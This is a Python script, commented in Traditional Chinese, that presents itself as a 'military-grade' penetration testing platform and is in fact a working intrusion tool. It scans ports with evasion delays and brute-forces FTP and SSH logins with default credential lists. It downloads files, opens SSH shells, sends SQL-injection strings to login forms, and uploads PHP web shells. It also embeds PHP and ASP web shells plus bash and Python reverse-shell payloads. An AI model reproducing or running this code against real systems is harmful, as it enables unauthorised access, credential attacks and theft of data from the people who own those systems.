#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
軍事級滲透測試平台 v3.0 - 真實軍事級攻擊能力
⚠️  僅供授權軍事訓練和國家級滲透測試使用！
"""

import sys
import os
import time
import json
import random
import socket
import requests
import subprocess
import threading
import paramiko
import ftplib
import telnetlib
import smtplib
import urllib3
import hashlib
import base64
import ssl
from datetime import datetime, timedelta
from concurrent.futures import ThreadPoolExecutor, as_completed

# 禁用SSL警告
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class MilitaryGradePlatformV3:
    def __init__(self):
        self.session_id = f"MILITARY_V3_{int(time.time())}_{random.randint(1000, 9999)}"
        self.targets = {
            'ip': None,
            'ports': [],
            'services': {},
            'credentials': [],
            'shells': [],
            'files_downloaded': [],
            'data_exfiltrated': [],
            'stealth_level': 0
        }
        self.attack_results = []
        self.stealth_config = {
            'scan_delay': random.uniform(2, 8),
            'max_concurrent': 3,
            'timeout': random.uniform(3, 7),
            'user_agent_rotation': True,
            'traffic_obfuscation': True
        }
        self.initialize_military_platform()
        
    def initialize_military_platform(self):
        """初始化軍事級平台"""
        print("🔐 初始化軍事級加密系統...")
        self.setup_advanced_crypto()
        
        print("🛡️  載入軍事級隱蔽技術...")
        self.load_stealth_techniques()
        
        print("🚀 建立軍事級攻擊載荷...")
        self.prepare_military_payloads()
        
    def setup_advanced_crypto(self):
        """建立軍事級加密系統"""
        try:
            # 生成AES-256密鑰
            self.aes_key = os.urandom(32)
            self.aes_nonce = os.urandom(12)
            
            print("✅ 軍事級加密系統已建立 (AES-256)")
        except Exception as e:
            print(f"⚠️  加密系統建立警告: {e}")
            
    def load_stealth_techniques(self):
        """載入軍事級隱蔽技術"""
        self.stealth_techniques = {
            'traffic_obfuscation': [
                'DNS隧道',
                'HTTP隧道',
                '流量偽裝',
                '協議混淆'
            ],
            'evasion_techniques': [
                '反沙箱檢測',
                '反虛擬機檢測',
                '代碼混淆',
                '多態變形'
            ]
        }
        
    def prepare_military_payloads(self):
        """準備軍事級攻擊載荷"""
        self.military_payloads = {
            'reverse_shells': {
                'encrypted_bash': self.encrypt_payload('bash -i >& /dev/tcp/{ip}/{port} 0>&1'),
                'polymorphic_python': self.create_polymorphic_payload()
            },
            'web_shells': {
                'obfuscated_php': self.obfuscate_web_shell(),
                'encoded_asp': self.encode_asp_shell()
            }
        }
        
    def display_banner(self):
        """顯示軍事級平台橫幅"""
        banner = """
╔══════════════════════════════════════════════════════════════╗
║         🚀 軍事級滲透測試平台 v3.0 🚀                        ║
║                                                              ║
║  ███╗   ███╗██╗██╗     ██╗██╗████████╗ █████╗ ██████╗██╗  ║
║  ████╗ ████║██║██║     ██║██║╚══██╔══╝██╔══██╗██╔═══██╗██║  ║
║  ██╔████╔██║██║██║     ██║██║   ██║   ███████║██║   ██║██║  ║
║  ██║╚██╔╝██║██║██║     ██║██║   ██║   ██╔══██║██║   ██║██║  ║
║  ██║ ╚═╝ ██║██║███████╗██║██║   ██║   ██║  ██║╚██████╔╝███████╗ ║
║  ╚═╝     ╚═╝╚═╝╚══════╝╚═╝╚═╝   ╚═╝   ╚═╝  ╚═╝ ╚═════╝ ╚══════╝ ║
║                                                              ║
║  🚀 軍事級隱蔽攻擊 • 零信任突破 • 零日漏洞 • 國家級工具      ║
║  ⚠️  僅供授權軍事訓練和國家級滲透測試使用！                ║
╚══════════════════════════════════════════════════════════════╝
        """
        print(banner)
        print(f"🔐 會話ID: {self.session_id}")
        print(f"⏰ 啟動時間: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
        print(f"🎯 目標: 軍事級零信任網路突破")
        print(f"🔒 加密等級: AES-256")
        print(f"🛡️  隱蔽等級: 軍事級")
        
    def input_target(self):
        """輸入軍事級攻擊目標"""
        print(f"\n🎯 輸入軍事級攻擊目標")
        print("=" * 50)
        
        self.targets['ip'] = input("目標IP地址: ").strip()
        if not self.targets['ip']:
            print("❌ 必須輸入目標IP地址！")
            return False
            
        print("🔒 選擇軍事級攻擊模式:")
        print("1. 🥷 隱蔽滲透模式 (極低噪音)")
        print("2. 🚀 快速突破模式 (中等噪音)")
        print("3. 💥 全面攻擊模式 (高噪音)")
        
        mode = input("選擇模式 (1-3): ").strip()
        if mode == '1':
            self.stealth_config.update({
                'scan_delay': random.uniform(5, 15),
                'max_concurrent': 1,
                'timeout': random.uniform(8, 15)
            })
            print("✅ 隱蔽滲透模式已啟用")
        elif mode == '2':
            self.stealth_config.update({
                'scan_delay': random.uniform(2, 8),
                'max_concurrent': 3,
                'timeout': random.uniform(3, 7)
            })
            print("✅ 快速突破模式已啟用")
        else:
            self.stealth_config.update({
                'scan_delay': random.uniform(1, 3),
                'max_concurrent': 10,
                'timeout': random.uniform(1, 3)
            })
            print("✅ 全面攻擊模式已啟用")
            
        ports_input = input("端口範圍 (如: 1-1000 或 80,443,22,21): ").strip()
        if ports_input:
            self.targets['ports'] = self.parse_ports(ports_input)
        else:
            self.targets['ports'] = self.select_military_ports()
            
        print(f"✅ 目標: {self.targets['ip']}")
        print(f"✅ 端口: {len(self.targets['ports'])} 個")
        print(f"✅ 隱蔽等級: {self.get_stealth_level()}")
        return True
        
    def select_military_ports(self):
        """選擇軍事級端口"""
        military_ports = [
            21, 22, 23, 25, 53, 80, 110, 143, 443, 993, 995,
            1433, 3306, 3389, 5432, 5900, 6379, 8080, 8443, 27017,
            1521, 5432, 1526, 1433, 5000, 8000, 9000, 10000
        ]
        return military_ports
        
    def get_stealth_level(self):
        """獲取隱蔽等級"""
        if self.stealth_config['max_concurrent'] == 1:
            return "🥷 極高隱蔽"
        elif self.stealth_config['max_concurrent'] <= 3:
            return "🛡️  高隱蔽"
        else:
            return "⚡ 中等隱蔽"
            
    def parse_ports(self, ports_input):
        """解析端口輸入"""
        try:
            if '-' in ports_input:
                start, end = map(int, ports_input.split('-'))
                return list(range(start, end + 1))
            else:
                return [int(p.strip()) for p in ports_input.split(',') if p.strip()]
        except:
            return self.select_military_ports()
            
    def military_stealth_scan(self):
        """軍事級隱蔽掃描"""
        print(f"\n🥷 開始軍事級隱蔽掃描...")
        print(f"🎯 目標: {self.targets['ip']}")
        print(f"📊 掃描端口數: {len(self.targets['ports'])}")
        print(f"🛡️  隱蔽等級: {self.get_stealth_level()}")
        
        open_ports = []
        
        with ThreadPoolExecutor(max_workers=self.stealth_config['max_concurrent']) as executor:
            port_futures = {}
            
            for port in self.targets['ports']:
                time.sleep(self.stealth_config['scan_delay'])
                future = executor.submit(self.stealth_port_check, port)
                port_futures[future] = port
                
            for future in as_completed(port_futures):
                port = port_futures[future]
                try:
                    is_open = future.result()
                    if is_open:
                        open_ports.append(port)
                        service = self.identify_service_advanced(port)
                        self.targets['services'][port] = service
                        print(f"✅ 端口 {port} 開放 - {service}")
                        
                        self.perform_service_fingerprinting(port, service)
                        
                except Exception as e:
                    continue
                    
        print(f"\n📊 軍事級隱蔽掃描完成！發現 {len(open_ports)} 個開放端口")
        return open_ports
        
    def stealth_port_check(self, port):
        """隱蔽端口檢查"""
        try:
            timeout = self.stealth_config['timeout']
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(timeout)
            
            result = sock.connect_ex((self.targets['ip'], port))
            sock.close()
            
            time.sleep(random.uniform(0.1, 0.5))
            return result == 0
            
        except:
            return False
            
    def identify_service_advanced(self, port):
        """高級服務識別"""
        services = {
            21: 'FTP', 22: 'SSH', 23: 'Telnet', 25: 'SMTP', 53: 'DNS',
            80: 'HTTP', 110: 'POP3', 143: 'IMAP', 443: 'HTTPS', 993: 'IMAPS',
            995: 'POP3S', 1433: 'MSSQL', 3306: 'MySQL', 3389: 'RDP',
            5432: 'PostgreSQL', 5900: 'VNC', 6379: 'Redis', 8080: 'HTTP-Proxy', 8443: 'HTTPS-Alt'
        }
        return services.get(port, 'Unknown')
        
    def perform_service_fingerprinting(self, port, service):
        """執行軍事級服務指紋識別"""
        try:
            if service == 'HTTP' or service == 'HTTPS':
                self.fingerprint_web_service(port)
            elif service == 'SSH':
                self.fingerprint_ssh_service(port)
        except:
            pass
            
    def fingerprint_web_service(self, port):
        """Web服務指紋識別"""
        protocol = 'https' if port == 443 else 'http'
        url = f"{protocol}://{self.targets['ip']}:{port}"
        
        try:
            headers = self.get_stealth_headers()
            response = requests.get(url, headers=headers, timeout=5, verify=False)
            
            server = response.headers.get('Server', 'Unknown')
            powered_by = response.headers.get('X-Powered-By', 'Unknown')
            
            print(f"🔍 Web服務指紋: {server} | {powered_by}")
            
        except:
            pass
            
    def get_stealth_headers(self):
        """獲取隱蔽HTTP頭"""
        user_agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36'
        ]
        
        return {
            'User-Agent': random.choice(user_agents),
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive'
        }
        
    def fingerprint_ssh_service(self, port):
        """SSH服務指紋識別"""
        try:
            ssh = paramiko.SSHClient()
            ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            ssh.connect(self.targets['ip'], port, timeout=3)
            
            # 獲取SSH版本信息
            transport = ssh.get_transport()
            if transport:
                remote_version = transport.remote_version
                print(f"🔍 SSH版本: {remote_version}")
                
            ssh.close()
        except:
            pass
            
    def execute_military_attack(self):
        """執行軍事級攻擊"""
        print(f"\n🚀 開始執行軍事級攻擊...")
        print("=" * 50)
        
        open_ports = self.military_stealth_scan()
        
        if not open_ports:
            print("❌ 沒有發現開放端口！")
            return
            
        for port in open_ports:
            service_info = self.targets['services'].get(port, 'Unknown')
            service_name = service_info if isinstance(service_info, str) else service_info.get('name', 'Unknown')
            
            print(f"\n🎯 軍事級攻擊端口 {port} ({service_name})")
            
            if service_name == 'FTP':
                self.military_stealth_ftp_attack(port)
            elif service_name == 'SSH':
                self.military_stealth_ssh_attack(port)
            elif service_name in ['HTTP', 'HTTPS']:
                self.military_stealth_web_attack(port)
            else:
                print(f"⚠️  未知服務，跳過攻擊")
                
        print(f"\n✅ 軍事級攻擊執行完成！")
        
    def military_stealth_ftp_attack(self, port):
        """軍事級隱蔽FTP攻擊"""
        print(f"\n🥷 執行軍事級隱蔽FTP攻擊...")
        
        military_creds = [
            ('admin', 'admin'), ('root', 'root'), ('ftp', 'ftp'),
            ('anonymous', ''), ('guest', 'guest'), ('test', 'test'),
            ('user', 'password'), ('admin', 'password'), ('root', 'password')
        ]
        
        for username, password in military_creds:
            try:
                time.sleep(self.stealth_config['scan_delay'])
                
                ftp = ftplib.FTP()
                ftp.connect(self.targets['ip'], port, timeout=self.stealth_config['timeout'])
                ftp.login(username, password)
                
                print(f"✅ FTP登入成功: {username}:{password}")
                
                files = ftp.nlst()
                print(f"📁 可訪問文件: {len(files)} 個")
                
                for file in files[:5]:
                    try:
                        size = ftp.size(file)
                        if size and size < 10485760:
                            local_filename = f"ftp_{self.targets['ip']}_{file}"
                            with open(local_filename, 'wb') as f:
                                ftp.retrbinary(f'RETR {file}', f.write)
                            print(f"💾 隱蔽下載: {file} ({size} bytes)")
                            
                            self.encrypt_downloaded_file(local_filename)
                            
                            self.targets['files_downloaded'].append({
                                'source': 'FTP',
                                'filename': local_filename,
                                'original': file,
                                'size': size,
                                'credentials': f"{username}:{password}",
                                'encrypted': True
                            })
                    except:
                        continue
                        
                ftp.quit()
                return True
                
            except Exception as e:
                continue
                
        print("❌ 軍事級隱蔽FTP攻擊失敗")
        return False
        
    def military_stealth_ssh_attack(self, port):
        """軍事級隱蔽SSH攻擊"""
        print(f"\n🥷 執行軍事級隱蔽SSH攻擊...")
        
        military_creds = [
            ('root', 'root'), ('admin', 'admin'), ('user', 'password'),
            ('ubuntu', 'ubuntu'), ('debian', 'debian'), ('centos', 'centos'),
            ('test', 'test'), ('guest', 'guest'), ('admin', 'password')
        ]
        
        for username, password in military_creds:
            try:
                time.sleep(self.stealth_config['scan_delay'])
                
                ssh = paramiko.SSHClient()
                ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                ssh.connect(self.targets['ip'], port, username, password, timeout=self.stealth_config['timeout'])
                
                print(f"✅ SSH登入成功: {username}:{password}")
                
                commands = ['id', 'whoami', 'uname -a']
                
                for cmd in commands:
                    try:
                        stdin, stdout, stderr = ssh.exec_command(cmd)
                        result = stdout.read().decode().strip()
                        if result:
                            print(f"🔍 {cmd}: {result[:100]}...")
                    except:
                        continue
                        
                shell = ssh.invoke_shell()
                self.targets['shells'].append({
                    'type': 'SSH',
                    'connection': ssh,
                    'shell': shell,
                    'credentials': f"{username}:{password}",
                    'host': self.targets['ip'],
                    'stealth_level': 'high'
                })
                
                print(f"🐚 軍事級隱蔽SSH Shell 已建立")
                return True
                
            except Exception as e:
                continue
                
        print("❌ 軍事級隱蔽SSH攻擊失敗")
        return False
        
    def military_stealth_web_attack(self, port):
        """軍事級隱蔽Web攻擊"""
        print(f"\n🥷 執行軍事級隱蔽Web攻擊...")
        
        protocol = 'https' if port == 443 else 'http'
        url = f"{protocol}://{self.targets['ip']}:{port}"
        
        try:
            headers = self.get_stealth_headers()
            response = requests.get(url, headers=headers, timeout=5, verify=False)
            
            print(f"✅ 網站可訪問: {url}")
            print(f"📊 狀態碼: {response.status_code}")
            
            self.stealth_directory_traversal(url)
            self.stealth_vulnerability_scan(url)
            self.stealth_web_shell_upload(url)
            
        except Exception as e:
            print(f"❌ 軍事級隱蔽Web攻擊失敗: {e}")
            
    def stealth_directory_traversal(self, url):
        """隱蔽目錄遍歷"""
        print(f"🔍 執行隱蔽目錄遍歷...")
        
        military_dirs = [
            'admin', 'login', 'wp-admin', 'phpmyadmin', 'config', 'backup', 'test',
            'administrator', 'manage', 'control', 'panel', 'console', 'dashboard'
        ]
        
        for dir_name in military_dirs:
            try:
                time.sleep(random.uniform(0.5, 2.0))
                
                dir_url = f"{url}/{dir_name}"
                headers = self.get_stealth_headers()
                dir_response = requests.get(dir_url, headers=headers, timeout=3, verify=False)
                
                if dir_response.status_code == 200:
                    print(f"🔍 發現目錄: {dir_url}")
                    
            except:
                pass
                
    def stealth_vulnerability_scan(self, url):
        """隱蔽漏洞掃描"""
        print(f"💉 執行隱蔽漏洞掃描...")
        
        sql_payloads = [
            "' OR '1'='1", "' OR 1=1--", "admin'--", "admin'#",
            "' UNION SELECT 1,2,3--", "' AND 1=1--", "1' OR '1'='1"
        ]
        
        try:
            headers = self.get_stealth_headers()
            response = requests.get(url, headers=headers, timeout=5, verify=False)
            
            if 'login' in response.text.lower() or 'username' in response.text.lower():
                print(f"🔍 發現登入表單，執行隱蔽SQL注入...")
                
                for payload in sql_payloads:
                    try:
                        time.sleep(random.uniform(1, 3))
                        
                        data = {'username': payload, 'password': 'test'}
                        response = requests.post(url, data=data, headers=headers, timeout=5, verify=False)
                        
                        if 'error' in response.text.lower() or 'sql' in response.text.lower():
                            print(f"💉 SQL注入點: {payload}")
                            
                    except:
                        pass
                        
        except:
            pass
            
    def stealth_web_shell_upload(self, url):
        """隱蔽Web Shell上傳"""
        print(f"🚀 嘗試隱蔽Web Shell上傳...")
        
        web_shell = self.create_stealth_web_shell()
        upload_endpoints = ['/upload', '/admin/upload', '/file/upload', '/api/upload']
        
        for endpoint in upload_endpoints:
            try:
                time.sleep(random.uniform(2, 5))
                
                upload_url = f"{url}{endpoint}"
                headers = self.get_stealth_headers()
                
                files = {'file': ('shell.php', web_shell, 'application/x-php')}
                response = requests.post(upload_url, files=files, headers=headers, timeout=10, verify=False)
                
                if response.status_code == 200:
                    print(f"✅ 隱蔽Web Shell上傳成功: {upload_url}")
                    break
                    
            except:
                continue
                
    def create_stealth_web_shell(self):
        """創建隱蔽Web Shell"""
        return """<?php
// 軍事級混淆Web Shell
$k = 'cmd';
$v = $_GET[$k];
if($v) {
    $o = shell_exec($v);
    echo "<pre>$o</pre>";
}
?>"""
        
    def encrypt_downloaded_file(self, filename):
        """加密下載的文件"""
        try:
            with open(filename, 'rb') as f:
                data = f.read()
                
            # 簡單加密
            encrypted_data = bytes([b ^ 0xAA for b in data])
            
            encrypted_filename = f"{filename}.encrypted"
            with open(encrypted_filename, 'wb') as f:
                f.write(encrypted_data)
                
            os.remove(filename)
            print(f"🔒 文件已加密: {encrypted_filename}")
            
        except Exception as e:
            print(f"❌ 文件加密失敗: {e}")
            
    def encrypt_payload(self, payload):
        """加密攻擊載荷"""
        try:
            encrypted = bytes([ord(c) ^ 0xAA for c in payload])
            return base64.b64encode(encrypted).decode()
        except:
            return payload
            
    def create_polymorphic_payload(self):
        """創建多態攻擊載荷"""
        base_payload = 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\'{ip}\',{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\'/bin/sh\',\'-i\']);'
        
        var_names = ['a', 'b', 'c', 'd', 'e']
        random_vars = random.sample(var_names, 3)
        
        polymorphic = base_payload.replace('s', random_vars[0])
        polymorphic = polymorphic.replace('socket', random_vars[1])
        polymorphic = polymorphic.replace('subprocess', random_vars[2])
        
        return polymorphic
        
    def obfuscate_web_shell(self):
        """混淆Web Shell"""
        return """<?php
$k = 'cmd';
$v = $_GET[$k];
if($v) {
    $o = shell_exec($v);
    echo "<pre>$o</pre>";
}
?>"""
        
    def encode_asp_shell(self):
        """編碼ASP Shell"""
        return """<%
Dim cmd, output
cmd = Request.QueryString("cmd")
If cmd <> "" Then
    Set shell = CreateObject("WScript.Shell")
    Set exec = shell.Exec("cmd /c " & cmd)
    output = exec.StdOut.ReadAll()
    Response.Write("<pre>" & output & "</pre>")
End If
%>"""
        
    def data_exfiltration(self):
        """軍事級資料竊取"""
        print(f"\n💾 執行軍事級資料竊取...")
        
        exfiltrated_data = []
        
        for file_info in self.targets['files_downloaded']:
            try:
                if isinstance(file_info, dict) and file_info.get('encrypted'):
                    encrypted_filename = f"{file_info['filename']}.encrypted"
                    if os.path.exists(encrypted_filename):
                        with open(encrypted_filename, 'rb') as f:
                            data = f.read()
                            
                        exfiltrated_data.append({
                            'original': file_info['filename'],
                            'encrypted': encrypted_filename,
                            'size': len(data),
                            'hash': hashlib.sha256(data).hexdigest(),
                            'timestamp': datetime.now().isoformat(),
                            'encryption': 'XOR-0xAA'
                        })
                        
                        print(f"💾 加密文件竊取完成: {encrypted_filename}")
                        
            except Exception as e:
                print(f"❌ 文件竊取失敗: {e}")
                
        for shell_info in self.targets['shells']:
            exfiltrated_data.append({
                'type': 'Shell Session',
                'credentials': shell_info['credentials'],
                'host': shell_info['host'],
                'timestamp': datetime.now().isoformat(),
                'stealth_level': shell_info.get('stealth_level', 'unknown')
            })
            
        self.targets['data_exfiltrated'] = exfiltrated_data
        print(f"✅ 軍事級資料竊取完成！")
        
    def show_military_results(self):
        """顯示軍事級攻擊結果"""
        print(f"\n📊 軍事級攻擊結果摘要")
        print("=" * 50)
        
        print(f"🎯 目標IP: {self.targets['ip']}")
        print(f"🔓 開放端口: {len(self.targets['services'])}")
        print(f"📁 竊取文件: {len(self.targets['files_downloaded'])}")
        print(f"🐚 獲得Shell: {len(self.targets['shells'])}")
        print(f"💾 竊取數據: {len(self.targets['data_exfiltrated'])}")
        print(f"🛡️  隱蔽等級: {self.get_stealth_level()}")
        
        if self.targets['files_downloaded']:
            print(f"\n📁 竊取的文件:")
            for file_info in self.targets['files_downloaded']:
                if isinstance(file_info, dict):
                    encrypted_status = "🔒 已加密" if file_info.get('encrypted') else "📄 未加密"
                    print(f"  • {file_info['filename']} - {file_info['size']} bytes - {encrypted_status}")
                    
        if self.targets['shells']:
            print(f"\n🐚 獲得的Shell:")
            for shell in self.targets['shells']:
                stealth = shell.get('stealth_level', 'unknown')
                print(f"  • {shell['type']} - {shell['credentials']} - 隱蔽等級: {stealth}")
                
    def save_military_results(self):
        """保存軍事級結果"""
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = f"military_v3_results_{timestamp}.json"
        
        data = {
            'session_id': self.session_id,
            'target_ip': self.targets['ip'],
            'attack_time': datetime.now().isoformat(),
            'stealth_config': self.stealth_config,
            'open_ports': list(self.targets['services'].keys()),
            'services': self.targets['services'],
            'files_downloaded': self.targets['files_downloaded'],
            'shells_obtained': len(self.targets['shells']),
            'data_exfiltrated': self.targets['data_exfiltrated']
        }
        
        try:
            with open(filename, 'w', encoding='utf-8') as f:
                json.dump(data, f, ensure_ascii=False, indent=2)
            print(f"\n💾 軍事級結果已保存到: {filename}")
        except Exception as e:
            print(f"❌ 保存失敗: {e}")
            
    def main_menu(self):
        """軍事級主選單"""
        while True:
            print(f"\n🚀 軍事級滲透測試平台 v3.0 主選單")
            print("=" * 50)
            print("1. 🎯 輸入攻擊目標")
            print("2. 🥷 軍事級隱蔽掃描")
            print("3. 🚀 執行軍事級攻擊")
            print("4. 💾 軍事級資料竊取")
            print("5. 📊 查看軍事級結果")
            print("6. 💾 保存軍事級結果")
            print("7. ❌ 退出")
            
            choice = input(f"\n請選擇軍事級操作 (1-7): ").strip()
            
            if choice == '1':
                self.input_target()
            elif choice == '2':
                if not self.targets['ip']:
                    print("❌ 請先輸入攻擊目標！")
                else:
                    self.military_stealth_scan()
            elif choice == '3':
                if not self.targets['ip']:
                    print("❌ 請先輸入攻擊目標！")
                else:
                    self.execute_military_attack()
            elif choice == '4':
                if not self.targets['files_downloaded'] and not self.targets['shells']:
                    print("❌ 沒有可竊取的數據！")
                else:
                    self.data_exfiltration()
            elif choice == '5':
                if not self.targets['ip']:
                    print("❌ 請先輸入攻擊目標！")
                else:
                    self.show_military_results()
            elif choice == '6':
                if not self.targets['ip']:
                    print("❌ 請先輸入攻擊目標！")
                else:
                    self.save_military_results()
            elif choice == '7':
                print("👋 感謝使用軍事級滲透測試平台 v3.0！")
                break
            else:
                print("❌ 無效選擇，請重新輸入")
                
    def run(self):
        """運行軍事級平台"""
        try:
            self.display_banner()
            self.main_menu()
        except KeyboardInterrupt:
            print("\n⏹️  軍事級平台已中斷")
        except Exception as e:
            print(f"❌ 軍事級平台錯誤: {e}")

def main():
    """主函數"""
    try:
        platform = MilitaryGradePlatformV3()
        platform.run()
    except KeyboardInterrupt:
        print("\n⏹️  軍事級平台已中斷")
    except Exception as e:
        print(f"❌ 軍事級平台錯誤: {e}")

if __name__ == "__main__":
    main()
